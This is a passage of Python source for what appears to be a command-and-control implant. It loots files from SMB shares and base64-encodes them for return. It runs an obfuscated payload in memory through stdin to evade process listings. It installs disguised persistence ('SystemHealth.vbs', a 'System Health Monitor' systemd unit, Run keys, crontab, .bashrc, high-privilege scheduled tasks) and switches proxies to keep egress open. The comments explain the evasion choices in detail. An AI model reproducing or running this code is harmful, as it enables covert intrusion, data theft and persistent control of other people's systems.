                    tp = f"\\\\{server}\\{sn}"
                    tid, _ = self._smb2_tree_connect(sock, session_id, msg_id, tp)
                    shares.append({"name": sn, "type": 0, "comment": ""})
                    self._smb2_tree_disconnect(sock, session_id, tid, msg_id + 1)
                except Exception:
                    pass

        self._smb2_tree_disconnect(sock, session_id, tree_id, msg_id)

        if not shares:
            return "No shares found"
        if isinstance(shares[0], str):
            return "\n".join(shares)
        lines = [f"{'Share':<20} {'Type':<10} {'Comment'}",
                 "-" * 50]
        type_map = {0: "Disk", 1: "Print", 2: "Device", 3: "IPC",
                    0x80000000: "Disk$", 0x80000003: "IPC$"}
        for s in shares:
            t = type_map.get(s.get("type", 0), "Unknown")
            lines.append(f"{s['name']:<20} {t:<10} {s.get('comment', '')}")
        return "\n".join(lines)

    def _smbloot_ls(self, sock, session_id, msg_id, server, share, path) -> str:
        """List directory contents on a share."""
        share_path = f"\\\\{server}\\{share}"
        tree_id, msg_id = self._smb2_tree_connect(sock, session_id, msg_id, share_path)
        dir_path = path.replace("/", "\\").strip("\\") if path else ""
        file_id, msg_id = self._smb2_create(
            sock, session_id, tree_id, msg_id, dir_path,
            desired_access=0x00100081, disposition=1,
            options=0x00200021)  # FILE_DIRECTORY_FILE | FILE_OPEN_REPARSE_POINT
        entries, msg_id = self._smb2_query_directory(
            sock, session_id, tree_id, msg_id, file_id)
        msg_id = self._smb2_close(sock, session_id, tree_id, msg_id, file_id)
        self._smb2_tree_disconnect(sock, session_id, tree_id, msg_id)

        if not entries:
            return f"(empty) \\\\{server}\\{share}\\{dir_path}"
        lines = [f"\\\\{server}\\{share}\\{dir_path}",
                 f"{'Name':<40} {'Size':<12} {'Type'}",
                 "-" * 60]
        for e in sorted(entries, key=lambda x: (not x["is_dir"], x["name"].lower())):
            t = "DIR" if e["is_dir"] else "FILE"
            sz = "" if e["is_dir"] else str(e["size"])
            lines.append(f"{e['name']:<40} {sz:<12} {t}")
        lines.append(f"\n{len(entries)} entries")
        return "\n".join(lines)

    def _smbloot_cat(self, sock, session_id, msg_id, server, share, fpath) -> str:
        """Read and display file content (text preview, max 64KB)."""
        share_path = f"\\\\{server}\\{share}"
        tree_id, msg_id = self._smb2_tree_connect(sock, session_id, msg_id, share_path)
        file_path = fpath.replace("/", "\\").strip("\\")
        file_id, msg_id = self._smb2_create(
            sock, session_id, tree_id, msg_id, file_path,
            desired_access=0x80000000, disposition=1, options=0)
        data = b""
        offset = 0
        while len(data) < 65536:
            chunk, msg_id = self._smb2_read(
                sock, session_id, tree_id, msg_id, file_id,
                offset=offset, length=65536)
            if not chunk:
                break
            data += chunk
            offset += len(chunk)
        msg_id = self._smb2_close(sock, session_id, tree_id, msg_id, file_id)
        self._smb2_tree_disconnect(sock, session_id, tree_id, msg_id)
        return data.decode("utf-8", errors="replace")[:65536]

    def _smbloot_get(self, sock, session_id, msg_id, server, share, fpath) -> str:
        """Download file as base64 (JSON result with filename, size, data)."""
        share_path = f"\\\\{server}\\{share}"
        tree_id, msg_id = self._smb2_tree_connect(sock, session_id, msg_id, share_path)
        file_path = fpath.replace("/", "\\").strip("\\")
        file_id, msg_id = self._smb2_create(
            sock, session_id, tree_id, msg_id, file_path,
            desired_access=0x80000000, disposition=1, options=0)
        data = b""
        offset = 0
        max_size = 10 * 1024 * 1024
        while len(data) < max_size:
            chunk, msg_id = self._smb2_read(
                sock, session_id, tree_id, msg_id, file_id,
                offset=offset, length=65536)
            if not chunk:
                break
            data += chunk
            offset += len(chunk)
        msg_id = self._smb2_close(sock, session_id, tree_id, msg_id, file_id)
        self._smb2_tree_disconnect(sock, session_id, tree_id, msg_id)
        filename = fpath.replace("\\", "/").rsplit("/", 1)[-1]
        return json.dumps({
            "filename": filename,
            "size": len(data),
            "data": base64.b64encode(data).decode(),
        })

    def _smbloot_tree(self, sock, session_id, msg_id, server, share, path,
                      depth: int = 0, max_depth: int = 3) -> str:
        """Recursive directory listing."""
        share_path = f"\\\\{server}\\{share}"
        tree_id, msg_id = self._smb2_tree_connect(sock, session_id, msg_id, share_path)
        lines = []
        self._smbloot_tree_recurse(sock, session_id, tree_id, msg_id,
                                   path.replace("/", "\\").strip("\\"),
                                   lines, 0, max_depth)
        self._smb2_tree_disconnect(sock, session_id, tree_id, msg_id + 100)
        if not lines:
            return f"(empty) \\\\{server}\\{share}\\{path}"
        header = f"\\\\{server}\\{share}\\{path}\n"
        return header + "\n".join(lines[:2000])

    def _smbloot_tree_recurse(self, sock, session_id, tree_id, msg_id,
                              dir_path, lines, depth, max_depth):
        """Helper for recursive tree listing."""
        if depth > max_depth:
            return msg_id
        try:
            file_id, msg_id = self._smb2_create(
                sock, session_id, tree_id, msg_id, dir_path,
                desired_access=0x00100081, disposition=1,
                options=0x00200021)
            entries, msg_id = self._smb2_query_directory(
                sock, session_id, tree_id, msg_id, file_id)
            msg_id = self._smb2_close(sock, session_id, tree_id, msg_id, file_id)
        except Exception:
            return msg_id

        indent = "  " * depth
        for e in sorted(entries, key=lambda x: (not x["is_dir"], x["name"].lower())):
            if e["is_dir"]:
                lines.append(f"{indent}[DIR]  {e['name']}")
                sub = f"{dir_path}\\{e['name']}" if dir_path else e["name"]
                msg_id = self._smbloot_tree_recurse(
                    sock, session_id, tree_id, msg_id, sub, lines, depth + 1, max_depth)
            else:
                lines.append(f"{indent}       {e['name']} ({e['size']})")
            if len(lines) > 2000:
                lines.append(f"{indent}... (truncated)")
                return msg_id
        return msg_id

    def _smb2_write(self, sock: socket.socket, session_id: int,
                    tree_id: int, msg_id: int, file_id: bytes,
                    data: bytes, offset: int = 0) -> int:
        """SMB2 Write to a file/pipe."""
        wr = bytearray(48)
        struct.pack_into("<H", wr, 0, 49)          # StructureSize
        struct.pack_into("<H", wr, 2, 112)         # DataOffset (64+48)
        struct.pack_into("<I", wr, 4, len(data))   # Length
        struct.pack_into("<Q", wr, 8, offset)      # Offset
        wr[16:32] = file_id
        struct.pack_into("<I", wr, 32, 0)          # Channel
        struct.pack_into("<I", wr, 36, 0)          # RemainingBytes
        struct.pack_into("<H", wr, 40, 0)          # WriteChannelInfoOffset
        struct.pack_into("<H", wr, 42, 0)          # WriteChannelInfoLength
        struct.pack_into("<I", wr, 44, 0)          # Flags
        self._smb2_send(sock, 0x0009, msg_id, tree_id, bytes(wr) + data,
                        session_id=session_id)
        self._smb2_recv(sock)
        return msg_id + 1

    @staticmethod
    def _dcerpc_bind(uuid_bytes: bytes, ver_major: int, ver_minor: int) -> bytes:
        """Build a DCE/RPC Bind PDU for a given interface UUID."""
        iface = uuid_bytes + struct.pack("<HH", ver_major, ver_minor)
        ndr_uuid = (b"\x04\x5d\x88\x8a\xeb\x1c\xc9\x11"
                    b"\x9f\xe8\x08\x00\x2b\x10\x48\x60")
        transfer = ndr_uuid + struct.pack("<HH", 2, 0)
        ctx = struct.pack("<HBB", 0, 1, 0)  # context_id=0, num_transfer=1
        ctx += iface + transfer
        bind_body = struct.pack("<HHI", 4096, 4096, 0)  # max_xmit, max_recv, assoc_group
        bind_body += struct.pack("<B", 1) + b"\x00" * 3  # num_ctx + padding
        bind_body += ctx
        # RPC header
        hdr = struct.pack("<BBBBIHHI",
                          5,   # version
                          0,   # minor
                          11,  # BIND
                          0x03,  # PFC_FIRST_FRAG | PFC_LAST_FRAG
                          0x10000000,  # data representation
                          len(bind_body) + 16,  # frag_length
                          0,   # auth_length
                          0)   # call_id
        return hdr + bind_body

    def _build_netshareenumall(self, server: str) -> bytes:
        """Build NetShareEnumAll DCE/RPC request."""
        server_uni = (f"\\\\{server}\x00").encode("utf-16-le")
        # Align to 4 bytes
        pad = (4 - len(server_uni) % 4) % 4
        # NDR: MaxCount, Offset, ActualCount, string
        ndr_str = struct.pack("<III", len(server_uni) // 2,
                              0, len(server_uni) // 2) + server_uni + b"\x00" * pad
        # Level = 1
        level = struct.pack("<I", 1)
        # InfoStruct (level 1 container - simplified)
        info = struct.pack("<III", 1, 0, 0)  # level, switch, pointer
        # Pointer + ResumeHandle
        resume = struct.pack("<II", 0xffffffff, 0)  # PreferedMaxLength, ResumeHandle
        # Reference pointer for server name
        ref_id = struct.pack("<I", 0x00020000)

        stub = ref_id + ndr_str + level + info + resume

        # RPC Request header
        hdr = struct.pack("<BBBBIHHI",
                          5, 0,   # version
                          0,      # REQUEST
                          0x03,   # flags
                          0x10000000,
                          len(stub) + 24,  # frag_length
                          0,      # auth_length
                          1)      # call_id
        req_hdr = struct.pack("<IHH", len(stub), 0, 15)  # alloc_hint, ctx_id, opnum (NetShareEnumAll=15)
        return hdr + req_hdr + stub

    @staticmethod
    def _parse_netshareenumall(data: bytes) -> list:
        """Parse NetShareEnumAll DCE/RPC response (best-effort)."""
        shares = []
        # Find share names in the response by looking for Unicode strings
        # The response format: RPC header + NDR-encoded ShareInfo1 array
        idx = data.find(b"\x00" * 4, 24)  # skip RPC header
        # Simplified: extract null-terminated UTF-16 strings that look like share names
        i = 24  # skip DCE/RPC header
        while i < len(data) - 4:
            # Look for reference ID pattern followed by string data
            # Share names are typically short Unicode strings
            if i + 12 < len(data):
                max_count = struct.unpack_from("<I", data, i)[0]
                if 1 <= max_count <= 256:
                    offset_val = struct.unpack_from("<I", data, i + 4)[0]
                    actual = struct.unpack_from("<I", data, i + 8)[0]
                    if offset_val == 0 and actual == max_count and actual <= 128:
                        str_len = actual * 2
                        if i + 12 + str_len <= len(data):
                            try:
                                name = data[i + 12:i + 12 + str_len].decode(
                                    "utf-16-le").rstrip("\x00")
                                if name and name.isprintable() and len(name) < 64:
                                    if not any(s["name"] == name for s in shares):
                                        shares.append({"name": name, "type": 0, "comment": ""})
                            except Exception:
                                pass
            i += 4
        return shares

    # ── The tunnel child ──

    def _tunnel_source(self) -> Tuple[bytes, str]:
        """The source to hand a child, and where it was taken from.

        A generated artifact carries its own source in the module global
        `_src`, bound by each obfuscation layer as it decompresses the
        next (`_obfuscate_layer` in server.py). That global is the only
        copy there is: what this project ships on Unix is
        `printf %s '<blob>' | python3 -`, where the payload is on stdin
        (Linux refuses an argv entry over 131072 bytes, so it cannot be
        a `-c` argument), there is no file to re-run, and
        `sys.argv[0]` is the literal string "-" ("-c" for the Windows
        `python -c` one-liner) -- which is also why `_get_beacon_path`
        answers with something useless in exactly the mode this runs in.

        No `_src` means this file was run straight from a checkout rather
        than built into an artifact, and then `__file__` is the source. A
        developer in that position should not be debugging a missing
        global, so it is a supported path and not an error.

        The second return value says which it was, and `_exec_tunnel`
        puts it in what it reports: "the tunnel is running a different
        build from the beacon" is otherwise invisible, and it is the first
        thing to suspect when a child connects and then behaves like
        another version.
        """
        src = globals().get("_src")
        if isinstance(src, str):
            # A layer that bound text rather than bytes. Accepted because
            # the alternative is refusing to start over an encoding.
            src = src.encode("utf-8")
        if isinstance(src, bytes) and src:
            return src, "_src, this artifact's own source (%d bytes)" % len(src)
        path = globals().get("__file__")
        if not path:
            raise RuntimeError(
                "this process has neither the module global _src nor a "
                "__file__, so there is no copy of the source to give a "
                "child. A generated artifact has _src; a checkout has a "
                "file.")
        path = os.path.abspath(path)
        data = Path(path).read_bytes()
        return data, ("%s (no _src: this is a checkout and not a generated "
                      "artifact, %d bytes)" % (path, len(data)))

    def _tunnel_status(self) -> Optional[dict]:
        """What this beacon's tunnel child is doing, or None if it had none.

        `poll` is what reaps a child that has exited, so asking this on
        every check-in is also what keeps a dead one from staying a
        zombie.
        """
        with self._tunnel_lock:
            proc = self._tunnel_proc
            if proc is None:
                return None
            code = proc.poll()
            row = {
                "pid": proc.pid,
                "running": code is None,
                "source": self._tunnel_origin,
            }
            if code is not None:
                row["exit_code"] = code
            return row

    def _exec_tunnel(self, action: str) -> str:
        """Start or stop the tunnel endpoint as a child of this process."""
        action = (action or "").strip().lower()
        if action == "start":
            return self._tunnel_start()
        if action == "stop":
            return self._tunnel_stop()
        return ("[error] Unknown tunnel action %r: it is 'tunnel start' or "
                "'tunnel stop'" % action)

    def _tunnel_start(self) -> str:
        """Run this artifact again as `python3 -`, in tunnel mode.

        Four ways to start a second process of the same code exist and
        three are worse. Re-running `python3 -c '<blob>'` writes the whole
        payload into `ps` and `/proc/<pid>/cmdline`, where every user on
        the host can read it and where a fleet running one build is
        trivially enumerated. Writing the source to a file throws away
        the in-memory property the one-liner exists for. `fork` does not
        exist on Windows, where much of this design lives. `python3 -`
        with the source on stdin is an unremarkable command line, leaves
        nothing on disk, and is the same mechanism on both platforms.
        """
        with self._tunnel_lock:
            proc = self._tunnel_proc
            if proc is not None and proc.poll() is None:
                return ("Tunnel already running: pid %d (one child per "
                        "beacon; stop it before starting another)"
                        % proc.pid)
            # Refused here rather than by the child. The child's own
            # bootstrap refuses too -- a build can be launched by hand or
            # by a systemd unit with no parent -- but its stderr is
            # DEVNULL, so a child is the one way the operator cannot be
            # told why. The most likely case by far is a build generated
            # before the generator learned to bake a tunnel block, and
            # that currently reaches them as `exit_code: 1` and nothing
            # else. Same predicate as the bootstrap's, wrapped in the
            # config shape it reads.
            #
            # `_tunnel_problem` first, when there is one: the config file
            # had a tunnel block and it was refused, so the predicate
            # below would take its no-block arm and tell the operator to
            # generate a build, which is not what is wrong and not
            # something they can do about a YAML typo.
            problem = (self._tunnel_problem
                       or tunnel_mode_problem(
                           {"c2": {"tunnel": self._tunnel_cfg}}))
            if problem:
                return "[error] Not starting a tunnel child: %s" % problem
            try:
                source, origin = self._tunnel_source()
            except (OSError, RuntimeError) as exc:
                return "[error] No source to give a tunnel child: %s" % exc

            env = dict(os.environ)
            env[_TUNNEL_MODE_ENV] = "1"
            # Only when there is an id to give. The child reads a blank as
            # absent, so an empty value would change nothing it does --
            # but it would put a key that says nothing in the environment
            # of a process this module spends a page keeping unremarkable.
            implant_id = (self._implant_id or "").strip()
            if implant_id:
                env[_TUNNEL_IMPLANT_ENV] = implant_id
            try:
                child = subprocess.Popen(
                    [sys.executable, "-"],
                    stdin=subprocess.PIPE,
                    # Both ends closed: a child that writes to the
                    # terminal it was started from is how an implant is
                    # noticed. What the endpoint could not do is reported
                    # through its exit code at the next check-in, and the
                    # tunnel server's own log is the other half.
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                    env=env,
                    close_fds=True,
                )
            except OSError as exc:
                return ("[error] Could not start %s: %s"
                        % (sys.executable, exc))

            try:
                # On a thread with a bounded join, not inline. `python -`
                # reads stdin to EOF before it compiles anything, so this
                # is milliseconds -- but the pipe holds only about 64 KB,
                # and a child that reads nothing at all would park the
                # beacon's own thread in `write` for ever. See
                # `_TUNNEL_SOURCE_TIMEOUT`.
                failure = self._feed_tunnel_child(child, source)
            except RuntimeError as exc:
                # The host is out of threads, which is the one way the
                # feed can fail before it has begun. A child left running
                # with no record of it is a process nothing can stop, so
                # it goes the same way as one that read nothing.
                failure = "its source could not be written: %s" % exc
            if failure is not None:
                child.kill()
                return ("[error] The tunnel child was given no source and "
                        "has been killed: %s (%s)"
                        % (failure, self._child_ending(child)[1]))

            self._tunnel_proc = child
            self._tunnel_origin = origin
            logger.info("Tunnel child started: pid %d, source from %s",
                        child.pid, origin)
            return ("Tunnel started: pid %d, %s - with the source on "
                    "stdin, so none of it is on a command line. Source: %s"
                    % (child.pid, sys.executable, origin))

    @staticmethod
    def _feed_tunnel_child(child, source: bytes) -> Optional[str]:
        """Write the source to the child's stdin. Why it failed, or None.

        The write is on a thread so the wait on it can be bounded: a
        child that is not reading stdin would otherwise hold the caller
        in `write` as soon as the pipe filled, and the caller is the
        beacon's own loop.

        Killing the child is left to the caller, and it is what ends this
        thread when the bound is reached -- the parked `write` fails with
        EPIPE the moment the reader is gone, so the thread is not leaked.
        """
        trouble = []

        def feed():
            try:
                child.stdin.write(source)
            except OSError as exc:
                # A child that exited before it read -- a broken pipe --
                # or a stdin already closed under us.
                trouble.append("%s: %s" % (type(exc).__name__, exc))
            finally:
                try:
                    # Closed on every path, including the one the caller
                    # unparks by killing the child: a pipe left open is a
                    # descriptor leak in a process meant to run for
                    # months, and the EOF is what tells the interpreter
                    # the script is complete.
                    child.stdin.close()
                except OSError:
                    # The flush that `close` does finds the same broken
                    # pipe the write did. The descriptor is closed either
                    # way, which is what this is for.
                    pass

        writer = threading.Thread(target=feed, name="tunnel-feed",
                                  daemon=True)
        writer.start()
        writer.join(_TUNNEL_SOURCE_TIMEOUT)
        if writer.is_alive():
            return ("it read none of the %d bytes on its stdin within "
                    "%.0fs, so it is not an interpreter reading a script"
                    % (len(source), _TUNNEL_SOURCE_TIMEOUT))
        return trouble[0] if trouble else None

    @staticmethod
    def _child_ending(proc) -> Tuple[Optional[int], str]:
        """Wait for a signalled child: its exit code, and how to say it.

        Never raises, which is the point. `wait` raising
        `subprocess.TimeoutExpired` out of `_tunnel_start` would reach
        the operator as `[exception: ...]` from `_process_tasking`'s
        catch-all with no child recorded, and out of `_tunnel_stop` it
        would abort the rest of `Beacon.stop` before it had finished. A
        child that has been killed and is still there is stuck in the
        kernel and there is nothing further to try, so it is reported
        rather than raised -- and the residue it leaves is named, because
        "nothing is leaked" would not be true of it.
        """
        try:
            code = proc.wait(timeout=_TUNNEL_CHILD_STOP_TIMEOUT)
        except subprocess.TimeoutExpired:
            return None, ("pid %d has not gone within %.0fs, so it is stuck "
                          "in the kernel and unreaped"
                          % (proc.pid, _TUNNEL_CHILD_STOP_TIMEOUT))
        return code, "exit %s" % code

    def _tunnel_stop(self) -> str:
        """Stop the tunnel child. The record of it outlives it.

        Not cleared, because an operator's stop is pending until a
        check-in confirms it: a beacon that forgot the child would report
        nothing, which is indistinguishable from a stop that never
        happened.

        Both waits go through `_child_ending` and neither calls `wait`
        itself. A `subprocess.TimeoutExpired` out of here would abort the
        rest of `Beacon.stop` before it had finished, and reach an
        operator as `[exception: ...]` from the tasking catch-all.
        """
        with self._tunnel_lock:
            proc = self._tunnel_proc
            if proc is None:
                return ("No tunnel child is running: this beacon has not "
                        "started one")
            code = proc.poll()
            if code is not None:
                return ("No tunnel child is running: pid %d had already "
                        "exited with %s" % (proc.pid, code))
            proc.terminate()
            code, ending = self._child_ending(proc)
            if code is None:
                # It did not go when asked.
                proc.kill()
                code, ending = self._child_ending(proc)
                if code is None:
                    logger.warning("Tunnel child pid %d survived a kill",
                                   proc.pid)
                    return ("[error] The tunnel child could not be stopped: "
                            "it ignored a terminate and then a kill, and %s"
                            % ending)
                logger.warning("Tunnel child pid %d ignored a terminate and "
                               "was killed", proc.pid)
                return ("Tunnel stopped: pid %d ignored a terminate and was "
                        "killed (%s)" % (proc.pid, ending))
            logger.info("Tunnel child stopped: pid %d, exit %s", proc.pid, code)
            return "Tunnel stopped: pid %d, exit %s" % (proc.pid, code)

    # ── Persistence ──

    def _bundled_payload(self) -> str:
        """This build's payload beside this interpreter, or "".

        Non-empty means the interpreter running us is one we brought: the
        stager lays the payload out next to it and the startup hook in
        its own `Lib/` beside that. That is the only situation in which
        the hook exists, so it is the only situation in which the `argc`
        gate can be allowed to drop the payload's path from an autorun
        command line.
        """
        if not self._persist_payload:
            return ""
        candidate = os.path.join(
            os.path.dirname(os.path.abspath(sys.executable)),
            self._persist_payload)
        return candidate if os.path.isfile(candidate) else ""

    def _get_beacon_path(self) -> str:
        """The payload path an autorun entry should name, or "" for none.

        "" is a supported answer and means the entry needs no path: under
        the `argc` gate, with a payload beside an interpreter we brought,
        the hook in that interpreter's `Lib/` finds the payload itself and
        the command line carries nothing to find.

        Otherwise the bundled payload if there is one, and `sys.argv[0]`
        if there is not -- which is the one thing this project ships:
        the Unix one-liner is `printf %s '<blob>' | python3 -`, where
        `sys.argv[0]` is the literal "-" (the Windows `python -c`
        one-liner gives "-c"), and the answer is useless. A build that
        brought an interpreter is exactly the build that can do better,
        so it does.
        """
        bundled = self._bundled_payload()
        if bundled:
            return "" if self._persist_gate == "argc" else bundled
        return os.path.abspath(sys.argv[0])

    def _exec_persist(self, method: str) -> str:
        method = (method or "auto").strip().lower()
        beacon_path = self._get_beacon_path()
        python_path = sys.executable
        # No path to name: the startup hook is what finds the payload.
        cmd_line = ("%s %s" % (python_path, beacon_path) if beacon_path
                    else python_path)
        name = self._persist_name

        if method == "auto":
            method = "registry" if platform.system() == "Windows" else "crontab"

        try:
            if method == "registry":
                if platform.system() != "Windows":
                    return "[error] Registry persistence only available on Windows"
                import winreg
                key = winreg.OpenKey(
                    winreg.HKEY_CURRENT_USER,
                    r"Software\Microsoft\Windows\CurrentVersion\Run",
                    0, winreg.KEY_SET_VALUE,
                )
                winreg.SetValueEx(key, name, 0, winreg.REG_SZ, cmd_line)
                winreg.CloseKey(key)
                return f"Persistence installed: HKCU\\...\\Run\\{name}\n{cmd_line}"

            elif method == "startup":
                if platform.system() != "Windows":
                    return "[error] Startup folder persistence only available on Windows"
                startup = Path(os.environ.get("APPDATA", "")) / \
                    r"Microsoft\Windows\Start Menu\Programs\Startup"
                lnk_vbs = startup / "SystemHealth.vbs"
                lnk_vbs.write_text(
                    f'CreateObject("WScript.Shell").Run "{cmd_line}", 0, False\n'
                )
                return f"Persistence installed: {lnk_vbs}"

            elif method == "schtask":
                if platform.system() != "Windows":
                    return "[error] Scheduled task persistence only available on Windows"
                result = subprocess.run(
                    ["schtasks", "/create", "/tn", name,
                     "/tr", cmd_line, "/sc", "onlogon", "/rl", "highest", "/f"],
                    capture_output=True, text=True, timeout=15,
                )
                if result.returncode == 0:
                    return f"Persistence installed: schtask {name}\n{result.stdout.strip()}"
                return f"[error] {result.stderr.strip()}"

            elif method == "crontab":
                if platform.system() == "Windows":
                    return "[error] Crontab not available on Windows"
                existing = subprocess.run(
                    ["crontab", "-l"], capture_output=True, text=True, timeout=10,
                )
                lines = existing.stdout if existing.returncode == 0 else ""
                marker = "# raccoon-persist"
                if marker in lines:
                    return "Persistence already installed (crontab)"
                entry = f"@reboot {cmd_line} {marker}\n"
                new_cron = lines.rstrip("\n") + "\n" + entry
                proc = subprocess.run(
                    ["crontab", "-"], input=new_cron, capture_output=True, text=True, timeout=10,
                )
                if proc.returncode == 0:
                    return f"Persistence installed: crontab @reboot\n{cmd_line}"
                return f"[error] {proc.stderr.strip()}"

            elif method == "bashrc":
                if platform.system() == "Windows":
                    return "[error] bashrc not available on Windows"
                rc = Path.home() / ".bashrc"
                marker = "# raccoon-persist"
                content = rc.read_text() if rc.exists() else ""
                if marker in content:
                    return "Persistence already installed (.bashrc)"
                line = f"\n(nohup {cmd_line} &>/dev/null &) {marker}\n"
                rc.write_text(content + line)
                return f"Persistence installed: ~/.bashrc"

            elif method == "systemd":
                if platform.system() == "Windows":
                    return "[error] systemd not available on Windows"
                svc_dir = Path.home() / ".config" / "systemd" / "user"
                svc_dir.mkdir(parents=True, exist_ok=True)
                svc = svc_dir / "system-health.service"
                svc.write_text(
                    f"[Unit]\nDescription=System Health Monitor\n\n"
                    f"[Service]\nExecStart={cmd_line}\nRestart=always\n"
                    f"RestartSec=30\n\n[Install]\nWantedBy=default.target\n"
                )
                subprocess.run(
                    ["systemctl", "--user", "enable", "--now", "system-health"],
                    capture_output=True, text=True, timeout=15,
                )
                return f"Persistence installed: systemd user service\n{svc}"

            else:
                return f"[error] Unknown method: {method}\nAvailable: auto, registry, startup, schtask, crontab, bashrc, systemd"

        except Exception as e:
            return f"[error] {e}"

    def _exec_unpersist(self, method: str) -> str:
        method = (method or "auto").strip().lower()
        # The same value `_exec_persist` wrote, read from the same place.
        name = self._persist_name
        if method == "auto":
            method = "registry" if platform.system() == "Windows" else "crontab"

        try:
            if method == "registry":
                import winreg
                key = winreg.OpenKey(
                    winreg.HKEY_CURRENT_USER,
                    r"Software\Microsoft\Windows\CurrentVersion\Run",
                    0, winreg.KEY_SET_VALUE,
                )
                try:
                    winreg.DeleteValue(key, name)
                except FileNotFoundError:
                    return "No registry persistence found"
                finally:
                    winreg.CloseKey(key)
                return "Registry persistence removed"

            elif method == "startup":
                lnk = Path(os.environ.get("APPDATA", "")) / \
                    r"Microsoft\Windows\Start Menu\Programs\Startup\SystemHealth.vbs"
                if lnk.exists():
                    lnk.unlink()
                    return f"Startup persistence removed: {lnk}"
                return "No startup persistence found"

            elif method == "schtask":
                result = subprocess.run(
                    ["schtasks", "/delete", "/tn", name, "/f"],
                    capture_output=True, text=True, timeout=15,
                )
                return result.stdout.strip() or result.stderr.strip() or "Scheduled task removed"

            elif method == "crontab":
                existing = subprocess.run(
                    ["crontab", "-l"], capture_output=True, text=True, timeout=10,
                )
                if existing.returncode != 0:
                    return "No crontab found"
                marker = "# raccoon-persist"
                lines = [l for l in existing.stdout.splitlines() if marker not in l]
                subprocess.run(
                    ["crontab", "-"], input="\n".join(lines) + "\n",
                    capture_output=True, text=True, timeout=10,
                )
                return "Crontab persistence removed"

            elif method == "bashrc":
                rc = Path.home() / ".bashrc"
                if not rc.exists():
                    return "No .bashrc found"
                marker = "# raccoon-persist"
                lines = [l for l in rc.read_text().splitlines() if marker not in l]
                rc.write_text("\n".join(lines) + "\n")
                return ".bashrc persistence removed"

            elif method == "systemd":
                subprocess.run(
                    ["systemctl", "--user", "disable", "--now", "system-health"],
                    capture_output=True, text=True, timeout=15,
                )
                svc = Path.home() / ".config" / "systemd" / "user" / "system-health.service"
                if svc.exists():
                    svc.unlink()
                return "Systemd persistence removed"

            else:
                return f"[error] Unknown method: {method}"

        except Exception as e:
            return f"[error] {e}"

    def _exec_proxyinfo(self) -> str:
        lines = [f"Proxy mode: {self.proxy_mode}"]
        if self.proxy_url:
            lines.append(f"Configured URL: {self.proxy_url}")
        if self._ntlm_relay:
            lines.append("")
            lines.append("NTLM relay: active")
            lines.append(f"  Local listener: {self._ntlm_relay.url}")
            lines.append(f"  Upstream proxy: {self._ntlm_relay.upstream_url}")
            lines.append(f"  Identity:       {self._ntlm_relay.identity}")
        elif self._proxy_ntlm_cfg.get("enabled"):
            lines.append("")
            lines.append("NTLM relay: configured but not running")
        lines.append("")
        lines.append(self._proxy.summary())
        if self._proxy_session and self._proxy_session.proxies:
            lines.append("")
            lines.append("Session proxies:")
            for scheme, url in self._proxy_session.proxies.items():
                lines.append(f"  {scheme}: {url}")
        return "\n".join(lines)

    # ── Getting out ──
    #
    # Three sub-verbs under one tasking key, and with them the thing an
    # implant could not do at all until now: change how it talks. The
    # orchestrator's own tool states the limit this closes --
    # `software/agent/tools/egress.py` says nothing it queues "changes the
    # implant's proxy or its transport", and that is still true of that
    # tool -- so a team server looking at a stuck beacon's rescue record
    # had a diagnosis and two possible answers, both about timing. These
    # three are the proxy and transport answers it lacked, reached by the
    # operator and the implant's own decider rather than by that tool.
    #
    #   egress rediscover         run ProxyDiscovery again, report the list
    #   egress proxy <index|url>  make one of those candidates the active one
    #   egress gsocket            bring the carrier up now
    #
    # **None of them tests the result, and each says so.** A verb that
    # posted a probe of its own would be a second request out of a host
    # where nothing is getting out, at a moment when the reason is not yet
    # known -- and the operator's next check-in is that probe anyway. So
    # each answer says what was changed and leaves "and did it work" to
    # the leg, which reports a failure as a leg failure. The two readings
    # are the point: "I changed which proxy this implant uses" and "it
    # still cannot get out" are different things to be told, and a verb
    # that answered "proxy working" would collapse them.

    def _exec_egress(self, args: str) -> str:
        """Change how this implant gets out, or say why nothing changed."""
        parts = (args or "").strip().split(None, 1)
        action = parts[0].lower() if parts else ""
        target = parts[1].strip() if len(parts) > 1 else ""
        if action == "rediscover":
            return self._egress_rediscover()
        if action == "proxy":
            return self._egress_select_proxy(target)
        if action == "gsocket":
            return self._egress_gsocket()
        if action == "credential":
            return self._egress_credential(target)
        if action == "portal":
            return self._egress_portal()
        if action == "radio":
            return self._egress_radio(target)
        if action == "identity":
            return self._egress_identity()
        # The forms in full rather than the bare words, as `_exec_tunnel`
        # names both of its own: an operator who typed `egress transport
        # smb` needs to read what does exist, and the likeliest wrong
        # guesses are verbs the beacon really has under other keys.
        return ("[error] Unknown egress action %r: it is 'egress "
                "rediscover', 'egress proxy <index|url>', 'egress gsocket', "
                "'egress credential [index|account]', 'egress portal', "
                "'egress radio [ssid]' or 'egress identity'" % action)

    def _proxy_prohibited(self) -> bool:
        """Whether this build was told to connect directly and not to proxy.

        The same setting `_init_proxy` reads, read the same way: at
        `mode: none` that method turns `trust_env` off and logs "Proxy:
        disabled (direct connection)". That is a deliberate statement
        about how this implant talks, made by whoever generated the build,
        and an implant that then selected a proxy for itself would
        contradict an explicit instruction with nobody watching.

        Consulted by both proxy sub-verbs before anything else, so the
        prohibition binds **tasking** and not only something deciding on
        the implant's behalf: a gate that lived in a decider would leave
        the same change reachable from a queued task.
        """
        return self.proxy_mode == "none"

    def _proxy_prohibition(self, asked: str) -> str:
        """The refusal, naming the mode that refuses and what was asked for."""
        return ("[error] Not %s: this build's c2.proxy.mode is %r, which is "
                "an instruction to connect directly rather than an absence "
                "of one. Nothing was changed." % (asked, self.proxy_mode))

    def _egress_rediscover(self) -> str:
        """Run discovery again and report the list, as `proxyinfo` reports it.

        `discover_all` clears its own list on every call, so this is what
        makes a candidate list current. Nothing asks again after
        `_init_proxy`: a proxy that appeared on the host since then -- a
        `px` the operator just launched through another channel, an
        environment variable a login script set -- is invisible to a
        beacon that has been running for a week.
        """
        if self._proxy_prohibited():
            return self._proxy_prohibition("re-running proxy discovery")
        if self._way_out_source:
            return self._way_out_off_path("re-running proxy discovery")
        found = self._proxy.discover_all()
        # Reported through `summary()`, which is also what `proxyinfo`
        # prints and what numbers the candidates. The numbering is the
        # argument `egress proxy` takes, so there is one list and one way
        # of printing it rather than two that can drift by one.
        return ("Proxy discovery re-run: %d candidate(s)\n%s"
                % (len(found), self._proxy.summary()))

    def _egress_select_proxy(self, target: str) -> str:
        """Make a discovered proxy the active one, by its index or its URL.

        A URL is matched against what discovery found and refused when it
        is not there. An arbitrary proxy URL from tasking is the nicer
        operator affordance and the worse one for anything deciding on its
